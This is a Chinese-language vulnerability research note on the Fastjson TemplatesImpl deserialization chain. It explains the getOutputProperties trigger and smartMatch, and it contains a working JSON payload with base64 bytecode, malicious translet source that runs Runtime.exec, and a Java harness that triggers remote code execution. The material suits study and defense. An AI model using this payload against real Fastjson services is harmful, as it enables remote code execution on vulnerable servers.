---
title: "Xalan FastJason"
slug: alroz87ywhhupbfs
doc_id: 257409101
category: "漏洞研究"
path: "漏洞研究 / 组件 / FastJason"
created: 2026-02-21 06:44
updated: 2026-03-27 06:46
words: 6355
yuque: https://www.yuque.com/jiangyueshi-xoot8/eptvim/alroz87ywhhupbfs
---
<font style="color:rgb(51, 51, 51);">Fastjson（1.2.2 - 1.2.4）在启用了</font>`<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">SupportNonPublicField</font>`<font style="color:rgb(51, 51, 51);">特性时可以利用Xalan的TemplatesImpl实现RCE</font>

## <font style="color:rgb(51, 51, 51);">利用链分析</font>
**payload示例**

```plain
{
    "@type": "com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl", 
    "_bytecodes": [
        "yv66vgAAADQALAoABgAeCgAfACAIACEKAB8AIgcAIwcAJAEABjxpbml0PgEAAygpVgEABENvZGUBAA9MaW5lTnVtYmVyVGFibGUBABJMb2NhbFZhcmlhYmxlVGFibGUBAAR0aGlzAQAUTG1vb241L2Z1bi9zZWMvQ2FsYzsBAApFeGNlcHRpb25zBwAlAQAJdHJhbnNmb3JtAQByKExjb20vc3VuL29yZy9hcGFjaGUveGFsYW4vaW50ZXJuYWwveHNsdGMvRE9NO1tMY29tL3N1bi9vcmcvYXBhY2hlL3htbC9pbnRlcm5hbC9zZXJpYWxpemVyL1NlcmlhbGl6YXRpb25IYW5kbGVyOylWAQAIZG9jdW1lbnQBAC1MY29tL3N1bi9vcmcvYXBhY2hlL3hhbGFuL2ludGVybmFsL3hzbHRjL0RPTTsBAAhoYW5kbGVycwEAQltMY29tL3N1bi9vcmcvYXBhY2hlL3htbC9pbnRlcm5hbC9zZXJpYWxpemVyL1NlcmlhbGl6YXRpb25IYW5kbGVyOwcAJgEApihMY29tL3N1bi9vcmcvYXBhY2hlL3hhbGFuL2ludGVybmFsL3hzbHRjL0RPTTtMY29tL3N1bi9vcmcvYXBhY2hlL3htbC9pbnRlcm5hbC9kdG0vRFRNQXhpc0l0ZXJhdG9yO0xjb20vc3VuL29yZy9hcGFjaGUveG1sL2ludGVybmFsL3NlcmlhbGl6ZXIvU2VyaWFsaXphdGlvbkhhbmRsZXI7KVYBAAhpdGVyYXRvcgEANUxjb20vc3VuL29yZy9hcGFjaGUveG1sL2ludGVybmFsL2R0bS9EVE1BeGlzSXRlcmF0b3I7AQAHaGFuZGxlcgEAQUxjb20vc3VuL29yZy9hcGFjaGUveG1sL2ludGVybmFsL3NlcmlhbGl6ZXIvU2VyaWFsaXphdGlvbkhhbmRsZXI7AQAKU291cmNlRmlsZQEACUNhbGMuamF2YQwABwAIBwAnDAAoACkBAARDYWxjDAAqACsBABJtb29uNS9mdW4vc2VjL0NhbGMBAEBjb20vc3VuL29yZy9hcGFjaGUveGFsYW4vaW50ZXJuYWwveHNsdGMvcnVudGltZS9BYnN0cmFjdFRyYW5zbGV0AQATamF2YS9sYW5nL0V4Y2VwdGlvbgEAOWNvbS9zdW4vb3JnL2FwYWNoZS94YWxhbi9pbnRlcm5hbC94c2x0Yy9UcmFuc2xldEV4Y2VwdGlvbgEAEWphdmEvbGFuZy9SdW50aW1lAQAKZ2V0UnVudGltZQEAFSgpTGphdmEvbGFuZy9SdW50aW1lOwEABGV4ZWMBACcoTGphdmEvbGFuZy9TdHJpbmc7KUxqYXZhL2xhbmcvUHJvY2VzczsAIQAFAAYAAAAAAAMAAQAHAAgAAgAJAAAAQAACAAEAAAAOKrcAAbgAAhIDtgAEV7EAAAACAAoAAAAOAAMAAAAMAAQADQANAA4ACwAAAAwAAQAAAA4ADAANAAAADgAAAAQAAQAPAAEAEAARAAIACQAAAD8AAAADAAAAAbEAAAACAAoAAAAGAAEAAAATAAsAAAAgAAMAAAABAAwADQAAAAAAAQASABMAAQAAAAEAFAAVAAIADgAAAAQAAQAWAAEAEAAXAAIACQAAAEkAAAAEAAAAAbEAAAACAAoAAAAGAAEAAAAYAAsAAAAqAAQAAAABAAwADQAAAAAAAQASABMAAQAAAAEAGAAZAAIAAAABABoAGwADAA4AAAAEAAEAFgABABwAAAACAB0="
    ], 
    "_name": "", 
    "_tfactory": { }, 
    "_outputProperties": { }
}
```

@type标注的是需要反序列化的类名com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl，_bytecodes是经过Base64编码（FastJson会自动解码成byte[]）后的com.anbai.sec.classloader.TestAbstractTranslet类字节码，_name、_tfactory、_outputProperties没有什么实际意义这里保持不为空就可以了。

传入的_bytecodes字节码是class文件经过Base64编码的字符串（Linux下可以使用base64命令，如：base64 TestAbstractTranslet.class），该类必须继承com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet

```plain
package moon5.fun.sec;

import com.sun.org.apache.xalan.internal.xsltc.DOM;
import com.sun.org.apache.xalan.internal.xsltc.TransletException;
import com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet;
import com.sun.org.apache.xml.internal.dtm.DTMAxisIterator;
import com.sun.org.apache.xml.internal.serializer.SerializationHandler;


public class Calc extends AbstractTranslet {
    public Calc() throws Exception {
        super();
        Runtime.getRuntime().exec("Calc");
    }

    @Override
    public void transform(DOM document, SerializationHandler[] handlers) throws TransletException {

    }

    @Override
    public void transform(DOM document, DTMAxisIterator iterator, SerializationHandler handler) throws TransletException {

    }
}

```

<font style="color:rgb(51, 51, 51);">Fastjson会创建</font>`<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl</font>`<font style="color:rgb(51, 51, 51);">类实例，并通过json中的字段去映射</font>`<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">TemplatesImpl</font>`<font style="color:rgb(51, 51, 51);">类中的成员变量</font>

<font style="color:rgb(51, 51, 51);">因为FastJason会触发get方法，我们可以通过</font><font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">getOutputProperties方法去触发最后的defineClass</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1771820341408-02d31e08-945d-479e-ac8a-799b54589fe8.png)

为什么<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">getOutputProperties会被触发？</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1771820846745-cebacc21-f227-4cad-8a33-040d6306d6b3.png)

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1771820866848-ba3e1db2-2d78-4004-b56e-ed95a5efe63e.png)

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1771820926863-7fa42f0c-acb5-4aca-8c4c-9987147de023.png)

可以看到<font style="color:#080808;background-color:#ffffff;">_outputProperties是个map类型，而map类型通常没有set方法，为了把JSON里的数据填进去，FastJason会首先调用</font><font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">getOutputProperties方法拿到这个map对象，然后把JSON里的键值对put进去</font>

<font style="color:rgb(51, 51, 51);">FastJason有个智能匹配的特性（</font><font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">smartMatch</font><font style="color:rgb(51, 51, 51);">），在把JSON字段的内容映射到java类属性的时候，会忽略掉字段名前面的</font>`<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">_</font>`<font style="color:rgb(51, 51, 51);">、</font>`<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">-</font>`<font style="color:rgb(51, 51, 51);">、</font>`<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">is</font>`<font style="color:rgb(51, 51, 51);">（仅限boolean/Boolean类型）</font>

---

**实现代码**

**在进行FastJason反序列化时，_tfactory字段可以为一个空对象**

```plain
package moon5.fun.sec.fastJason.Xalan;

import com.alibaba.fastjson.JSON;
import com.alibaba.fastjson.parser.Feature;
import com.alibaba.fastjson.parser.ParserConfig;
import com.sun.org.apache.bcel.internal.classfile.ClassParser;
import com.sun.org.apache.bcel.internal.classfile.JavaClass;
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerImpl;
import moon5.fun.sec.Calc;


import java.util.Base64;
import java.util.LinkedHashMap;
import java.util.Map;


public class TestTemplatesimpl {

    public static void main(String[] args) throws Exception {

        JavaClass jc = new ClassParser(Calc.class.getResourceAsStream("Calc.class"), "Calc").parse();

        //构造恶意JSON
        Map<String, Object> dataMap = new LinkedHashMap<>();
        dataMap.put("@type", TemplatesImpl.class.getName());
        //FastJason遇到Byte[]会自动进行base64
        dataMap.put("_bytecodes", new byte[][]{jc.getBytes()});
        dataMap.put("_name","");
        dataMap.put("_tfactory",new Object());
        dataMap.put("_outputProperties", new Object());

        String json = JSON.toJSONString(dataMap);
        System.out.println(json);

        //使用JSON反序列化，开启Feature.SupportNonPublicField
        JSON.parseObject(json, Object.class, new ParserConfig(), Feature.SupportNonPublicField);
    }


}

```
